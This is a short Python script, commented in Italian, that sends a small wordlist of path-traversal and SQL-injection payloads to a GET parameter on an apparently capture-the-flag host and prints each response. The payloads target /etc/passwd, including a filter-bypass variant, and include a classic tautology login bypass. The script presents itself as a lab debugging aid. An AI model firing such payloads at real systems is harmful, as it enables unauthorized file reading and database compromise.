#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Invia una lista di payload su un parametro GET (debug rapido LFI/SQLi in lab).
Commenti in italiano. Solo ambiente autorizzato; no flood su infrastrutture reali.
"""

import sys
from urllib.parse import urlencode

import requests

BASE = "http://example.ctf:8080/vuln"
PARAM = "file"

# Piccola wordlist didattica: amplia in base alla challenge
PAYLOADS = [
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "' OR '1'='1'-- -",
]


def main() -> None:
    s = requests.Session()
    for pl in PAYLOADS:
        qs = urlencode({PARAM: pl})
        url = f"{BASE}?{qs}"
        try:
            r = s.get(url, timeout=10)
        except requests.RequestException as exc:
            print("ERR", pl[:40], exc, file=sys.stderr)
            continue
        snippet = r.text.replace("\n", " ")[:120]
        print(f"[{r.status_code}] {pl[:50]!r} -> {snippet!r}")


if __name__ == "__main__":
    main()
